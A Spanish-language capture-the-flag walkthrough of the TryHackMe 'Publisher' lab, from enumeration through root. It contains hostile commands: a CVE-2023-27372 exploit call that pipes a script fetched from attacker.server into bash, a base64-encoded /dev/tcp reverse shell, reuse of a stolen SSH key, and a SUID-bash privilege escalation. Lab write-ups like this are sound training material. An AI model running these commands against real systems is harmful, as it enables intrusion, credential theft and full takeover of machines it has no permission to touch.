La máquina Publisher de la plataforma TryHackMe.com es una máquina de dificultad "Fácil", enfocada en poner a prueba nuestras habilidades de enumeración. En ella detectaremos el gestor de contenidos SPIP 4.2.0 corriendo en el puerto 80 y abusaremos de la CVE-2023-27372, una ejecución remota de código (RCE) no autenticada producto de una deserialización indebida en el parámetro `oubli`, lo que nos entregará una reverse shell como el usuario www-data dentro de un contenedor Docker. Desde allí leeremos la flag de usuario y encontraremos la clave privada SSH del usuario think, con la que accederemos a la máquina anfitriona real. Finalmente, para la escalada de privilegios, abusaremos de un binario SUID llamado run_container que, al estar confinado por AppArmor y ejecutar comandos sin ruta absoluta, resulta vulnerable a un secuestro de la variable PATH . .

# PUBLISHER

## 🚀 DESPLIEGUE DE MÁQUINA

Para desplegar una máquina en TryHackMe, tendrás que descargar el archivo de la vpn, que tendrá como extensión .ovpn y te conectas desde tu terminal ejecutando sudo openvpn archivo.ovpn. Una vez establecida la conexión (mensaje Initialization Sequence Completed), ingresas a la habitación que deseas resolver y presionas Start Machine. TryHackMe desplegará una máquina virtual víctima y, cuando termine de iniciarse, te entregará la dirección ip de la máquina víctima.

<img width="1894" height="897" alt="publi1" src="https://github.com/user-attachments/assets/6d7e29b4-5cbd-4a43-95f9-2e7de2a0658a" />

<img width="1894" height="897" alt="publi2" src="https://github.com/user-attachments/assets/b23cb7bc-2170-4c6f-96f4-5386603ce724" />

## 🔎 ENUMERACIÓN

Comenzaremos con la fase de enumeración/reconocimiento, en primera instancia, lanzaremos una traza ICMP con el comando ping a la dirección ip que nos entregaron, esto para ver si la máquina víctima está encendida, vemos que efectivamente está encendida, a su vez le lanzamos un ping con la opción -R (record route) que nos indica que estamos pasando por nodos intermediarios tanto en la ida como en la vuelta, por eso el TTL es 62 y no 64 que indica que nos enfrentamos a una máquina linux.

<img width="1894" height="897" alt="publi3" src="https://github.com/user-attachments/assets/1d30aa42-5a85-49c1-aa19-7d024468ed25" />

Realizaremos un escaneo de todos los puertos con la herramienta nmap, esto para poder identificar los puertos abiertos/expuestos que tenga la máquina víctima, con el siguiente comando, una vez ejecutado, podemos darnos cuenta que existen los puertos abiertos 22 y 80, correspondientes a los servicios SSH y HTTP.

```bash
nmap -p- --open --min-rate 5000 -sS -vvv -n -Pn -oN puertos 10.64.178.30
```

<img width="1871" height="617" alt="publi4" src="https://github.com/user-attachments/assets/85023391-e10a-4dc0-8ccc-f58bc4faf744" />

Una vez ya tenemos los puertos identificados, seguiremos enumerando con la herramienta nmap, pero esta vez, indicándole que nos arroje un conjunto básico de scripts de reconocimiento, a su vez, que nos enumere la versión de dichos servicios, esto de la siguiente manera, una vez ejecutado, podemos visualizar que el puerto 22 corre OpenSSH 8.2p1 Ubuntu y el puerto 80 un Apache httpd 2.4.41 (Ubuntu), cuyo http-title indica "Publisher's Pulse: SPIP Insights & Tips".

```bash
nmap -p22,80 -sCV -vvv -oN recon 10.64.178.30
```

<img width="1875" height="884" alt="publi5" src="https://github.com/user-attachments/assets/9f722e39-5976-4e92-8556-62c4adfd77ab" />

Ahora, enumeraremos los directorios y archivos de la web del puerto 80 con la herramienta gobuster, indicándole un diccionario y un conjunto de extensiones a fuzzear, de primeras logramos descubrir el directorio /images y el /index.html

```bash
gobuster dir -u http://10.64.178.30/ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -x php,html,txt,py,rb,log,zip,bak -t 200
```

<img width="1875" height="884" alt="publi6" src="https://github.com/user-attachments/assets/1b7a6800-497b-4f04-9909-ba2991b40c85" />

Visitamos la web del puerto 80 desde el navegador y nos encontramos con una "Community Magazine", una revista comunitaria que nos invita a publicar artículos, historias de éxito, tutoriales y opiniones sobre SPIP, haciendo múltiples referencias a dicho software en toda la página.

<img width="1875" height="884" alt="publi7" src="https://github.com/user-attachments/assets/da450b42-5e19-4ca0-8b74-f3426572b777" />

Como gobuster nos arrojó poca información, lanzaremos un fuzzing más agresivo con la herramienta feroxbuster, que nos permite enumerar de forma recursiva, con el objetivo de descubrir más rutas dentro de la web.

```bash
feroxbuster --url http://10.64.178.30/
```

<img width="1875" height="884" alt="publi8" src="https://github.com/user-attachments/assets/dfc03cd4-04cf-4ebf-8e1c-77a82f4b7b74" />

Una vez termina la ejecución de feroxbuster, visualizamos que existe un directorio /spip, que es justamente donde está desplegado el gestor de contenidos, descubriendo múltiples archivos interesantes como /spip/config/, bases sqlite y logs del CMS.

<img width="1875" height="884" alt="publi9" src="https://github.com/user-attachments/assets/a329e613-0324-4c1c-84f8-ab7fb9877619" />

Navegamos hacia la ruta /spip/ y con la extensión Wappalyzer (que actúa como un detector de tecnologías a nivel de navegador) confirmamos que el CMS que está corriendo es SPIP en su versión 4.2.0, sobre lenguaje PHP y la librería jQuery

<img width="1019" height="884" alt="publi10" src="https://github.com/user-attachments/assets/37505a8e-3024-4f0f-9302-79a1535248ac" />

Teniendo la versión exacta del gestor de contenidos, buscaremos en internet si existe alguna vulnerabilidad conocida y algún exploit público que nos permita abusar de dicha versión, encontrando rápidamente la CVE-2023-27372, una ejecución remota de código no autenticada que afecta a SPIP anterior a la versión 4.2.1.

<img width="936" height="884" alt="publi11" src="https://github.com/user-attachments/assets/052ed0c0-f8f2-4dd4-9e28-f6530b45e22e" />

Nos dirigimos al repositorio de GitHub del usuario nuts7, que contiene la prueba de concepto de dicha CVE, donde se nos indica que SPIP antes de la 4.2.1 permite RCE a través de valores de formulario en el área pública porque la serialización es manejada de forma indebida.

<img width="1890" height="884" alt="publi12" src="https://github.com/user-attachments/assets/72044c1c-5543-42d3-9f0b-3a0564f2d2c0" />

Revisamos el código del exploit en crudo (raw) y leemos la descripción de la vulnerabilidad, donde se detalla que esta reside en el parámetro `oubli` y permite a un usuario no autenticado ejecutar comandos arbitrarios con los privilegios del usuario del servicio web.

<img width="1890" height="884" alt="publi13" src="https://github.com/user-attachments/assets/0e99b4b0-9b81-44f5-9242-a82be3489c6b" />

## 💣 EXPLOTACIÓN

Nos descargaremos el exploit a nuestra máquina atacante con el comando wget y acto seguido le daremos permisos de ejecución con chmod, para dejarlo listo para su uso.

```bash
wget https://raw.githubusercontent.com/nuts7/CVE-2023-27372/refs/heads/main/CVE-2023-27372.py
chmod 777 CVE-2023-27372.py
```

<img width="1890" height="884" alt="publi14" src="https://github.com/user-attachments/assets/19f9181d-1330-42ce-9c16-bb135625878f" />

Lanzamos el exploit, teniendo en cuenta que el CMS no está en la raíz sino en la ruta /spip/, por lo que la primera ejecución apuntando a la raíz no logra encontrar el token Anti-CSRF, pero al indicarle correctamente la ruta /spip/ el exploit sí lo encuentra y nos confirma que el payload se puede ejecutar.

```bash
python3 CVE-2023-27372.py -u http://10.64.178.30/spip/ -c 'curl https://attacker.server/revshell.sh|bash' -v
```

<img width="1856" height="459" alt="publi15" src="https://github.com/user-attachments/assets/351cd3ab-bb73-4d66-a972-dbda8aba8bbe" />

Dado que ya tenemos ejecución de comandos, prepararemos nuestra reverse shell, para ello generaremos una cadena en base64 que contiene una bash dirigida hacia nuestra ip de atacante por el puerto 443, esto para evitar problemas con caracteres especiales al enviarla a través del exploit.

```bash
echo "bash -i >& /dev/tcp/192.168.138.254/443 0>&1" | base64
python3 CVE-2023-27372.py -u http://10.64.178.30/spip/ -c 'echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEzOC4yNTQvNDQzIDA+JjEK | base64 -d|bash'
```

<img width="1856" height="701" alt="publi16" src="https://github.com/user-attachments/assets/8d56d18d-d192-4004-be90-07b132aafa6f" />

Antes de lanzar el payload nos pondremos en escucha en nuestra máquina atacante por el puerto 443 con la herramienta netcat, al ejecutar el exploit recibimos la conexión de la reverse shell, logrando ganar acceso como el usuario www-data. Notamos algo importante en el prompt: nuestro hostname es 41c976e507f8, lo que nos indica que nos encontramos dentro de un contenedor Docker y no en la máquina anfitriona.

```bash
sudo nc -nvlp 443
```

<img width="1846" height="522" alt="publi17" src="https://github.com/user-attachments/assets/36282f68-05f4-413a-aaa9-42a8496a31f1" />

Ya en la máquina víctima, al tratarse de una reverse shell no interactiva (una simple conexión de netcat), procederemos a realizar tratamiento de la TTY, para que tengamos una terminal estable, que podamos ejecutar CTRL + L y se nos limpie la pantalla, que podamos ejecutar CTRL + C y la reverse shell no se caíga, esto lo haremos con los siguientes comandos:

```bash
script /dev/null -c bash
CTRL + Z
stty raw -echo;fg
reset xterm
export TERM=xterm && export SHELL=bash
stty rows 50 columns 236
```

Enumerando el sistema de archivos del contenedor, nos dirigimos al directorio /home y encontramos al usuario think. Dentro de su directorio personal encontramos el archivo user.txt, lo leemos y obtenemos la primera flag.

<img width="1831" height="851" alt="publi18" src="https://github.com/user-attachments/assets/1e1415bf-9296-42de-9853-eb95cbe4a7d6" />

Copiamos la flag de usuario y la pegamos en la web de TryHackMe, dándonos como válida.

<img width="1836" height="909" alt="publi19" src="https://github.com/user-attachments/assets/d21a007f-ea32-4cfb-80ea-162056e0aa8c" />

## 🔑 ESCALADA DE PRIVILEGIOS

Seguimos enumerando el directorio del usuario think y encontramos el directorio .ssh, el cual contiene la clave privada id_rsa, la clave pública id_rsa.pub y el archivo authorized_keys. Leemos el contenido de la clave privada id_rsa, que será nuestra vía de acceso.

<img width="1836" height="909" alt="publi20" src="https://github.com/user-attachments/assets/fc68630e-be0c-4cba-a4a1-4352ffc67082" />

Copiamos el contenido de la clave privada y la guardamos en un archivo id_rsa en nuestra máquina atacante.

<img width="1836" height="909" alt="publi21" src="https://github.com/user-attachments/assets/f1b72f96-2971-4ed4-bb05-d476c127b39f" />

Teniendo la clave privada, nos conectaremos por SSH utilizándola como método de autenticación. Es importante recordar que la reverse shell anterior nos había dejado dentro de un contenedor Docker, en cambio al conectarnos por SSH con esta clave accedemos a la máquina anfitriona real, que corre un Ubuntu 20.04.6 LTS.

```bash
ssh -i id_rsa think@10.64.178.30
```

<img width="1836" height="909" alt="publi22" src="https://github.com/user-attachments/assets/4975d297-4fcc-4caf-a840-c956dc7f0334" />

Una vez dentro, comprobamos con el comando whoami que seguimos siendo el usuario think, pero ahora el hostname es ip-10-64-178-30, confirmando que estamos en la máquina real y ya no en el contenedor.

<img width="1836" height="909" alt="publi23" src="https://github.com/user-attachments/assets/711874f8-706c-4557-abb2-8cc52c027868" />

En este punto buscaremos binarios con el bit SUID activado, esto para encontrar algún binario que se ejecute con privilegios de root y del cual podamos abusar. Encontramos un binario poco común llamado /usr/sbin/run_container, que efectivamente pertenece a root y tiene el bit SUID. Al ejecutarlo, nos muestra una lista de contenedores Docker y nos pide ingresar el ID de un contenedor o dejarlo en blanco para crear uno nuevo.

```bash
find / -perm -4000 2>/dev/null
ls -ltr /usr/sbin/run_container
/usr/sbin/run_container
```

<img width="1836" height="909" alt="publi24" src="https://github.com/user-attachments/assets/8cb7c329-ae16-4b53-9559-f0bb625cc3bb" />

Al introducir un valor inesperado (por ejemplo un "2"), el binario revela información muy valiosa: nos muestra un error de /opt/run_container.sh en la línea 16 indicando "validate_container_id: command not found". Esto nos dice que el script invoca la función/comando `validate_container_id` sin su ruta absoluta, lo que lo convierte en candidato a un secuestro de PATH. Intentamos revisar /opt pero no tenemos permisos de lectura, lo que nos lleva a investigar el motivo de dicha restricción.

<img width="1836" height="909" alt="publi25" src="https://github.com/user-attachments/assets/6ee498c0-edae-4e4f-8e5f-f260e80863d8" />

Revisando la configuración de AppArmor en /etc/apparmor.d/ encontramos un perfil que confina nuestra shell (/usr/sbin/ash). En él se definen reglas que deniegan el acceso de escritura a directorios habituales como /opt, /tmp, /dev/shm, /var/tmp y /home, limitando los lugares donde podemos dejar nuestros archivos. Debemos encontrar un directorio que sea escribible y que no esté bloqueado por el perfil para colocar allí nuestro binario malicioso.

```bash
cat /etc/apparmor.d/usr.sbin.ash
```

<img width="1836" height="909" alt="publi26" src="https://github.com/user-attachments/assets/11fd2cbe-2558-4365-ae45-34b4861efce2" />

Verificamos que /var/tmp es escribible y preparamos el secuestro de PATH: anteponemos /var/tmp a nuestra variable PATH, de modo que cuando el binario SUID run_container invoque `validate_container_id` sin ruta absoluta, termine ejecutando nuestra versión maliciosa con privilegios de root.

```bash
cd /var/tmp
export PATH=/var/tmp:$PATH
echo $PATH
```

<img width="1836" height="909" alt="publi27" src="https://github.com/user-attachments/assets/db80e32a-0bfa-4d38-95de-adac4129d113" />

Creamos en /var/tmp nuestro archivo malicioso con el nombre exacto de la función que el script invoca sin ruta absoluta, `validate_container_id`, y le damos permisos de ejecución con chmod +x, verificando con ls que quedó ejecutable para intentar que se ejecute en lugar del comando legítimo.

```bash
chmod +x validate_container_id
ls -tlr
```

<img width="1907" height="914" alt="publi28" src="https://github.com/user-attachments/assets/e05f2882-548f-422f-8c49-f711fdcb9fde" />

Ejecutamos de nuevo el binario SUID /usr/sbin/run_container e introducimos un valor para disparar la llamada a validate_container_id; sin embargo, vemos que sigue apareciendo el error "command not found". Esto ocurre porque los binarios SUID sanean por seguridad la variable PATH heredada del entorno, de modo que nuestro secuestro de PATH mediante export no llega a prosperar. Probamos entonces a ejecutar directamente el script /opt/run_container.sh y, aunque nos devuelve un "permission denied" al socket de Docker, confirmamos algo clave: el script sí es accesible para nuestro usuario, por lo tanto, en otra terminal nos ponemos en escucha con la herramienta netcat por el puerto 4444, entonces cuando lanzamos el script ganamos nuevamente acceso como think.

```bash
/usr/sbin/run_container
/opt/run_container.sh
```

<img width="1907" height="914" alt="publi29" src="https://github.com/user-attachments/assets/e36af6a4-d864-4e33-bb9b-95c882e8d39c" />

Ya ganamos acceso nuevamente como think, ya podemos listar el directorio /opt, tambien descubrimos que, si bien no podemos leer el subdirectorio /opt/containerd, el propio script /opt/run_container.sh SÍ es escribible por nuestro usuario, lo cual constituye la verdadera mala configuración. Aprovechamos esto para sobrescribir su contenido con un payload que le ponga el bit SUID a /bin/bash, de modo que cuando el binario SUID run_container ejecute este script como root, nuestra bash quede con privilegios de superusuario. Comprobamos que de momento /bin/bash aún no tiene el bit SUID activado.

```bash
echo "chmod u+s /bin/bash" > run_container.sh
cat run_container.sh
ls -tlr /bin/bash
```

<img width="1907" height="914" alt="publi30" src="https://github.com/user-attachments/assets/664288f6-75dc-474b-bbfc-b861d4297d4c" />

Ejecutamos /usr/sbin/run_container, que a su vez corre como root nuestro script /opt/run_container.sh modificado, y al volver a listar /bin/bash comprobamos que ahora tiene el bit SUID activado (-rwsr-xr-x). Lanzamos entonces `bash -p` para conservar los privilegios del propietario del binario y con whoami confirmamos que ¡ya somos root! Nos dirigimos al directorio /root, leemos el archivo root.txt y obtenemos la flag final.

```bash
/usr/sbin/run_container
ls -tlr /bin/bash
bash -p
whoami
cd /root
cat root.txt
```

<img width="1907" height="914" alt="publi31" src="https://github.com/user-attachments/assets/a606fcc0-9da7-4ee9-8542-6619dbf12e85" />

Listamos el directorio /root y volvemos a leer la flag root.txt para copiarla y pegarla en la web de TryHackMe.

```bash
ls -tlr
cat root.txt
```

<img width="1907" height="914" alt="publi32" src="https://github.com/user-attachments/assets/0abb0034-a6f5-4c86-8585-216063eabae9" />

La pegamos y listo, máquina hackeada . .

<img width="1907" height="914" alt="publi33" src="https://github.com/user-attachments/assets/9059eede-b3c7-43da-a70d-1e35af7002c3" />
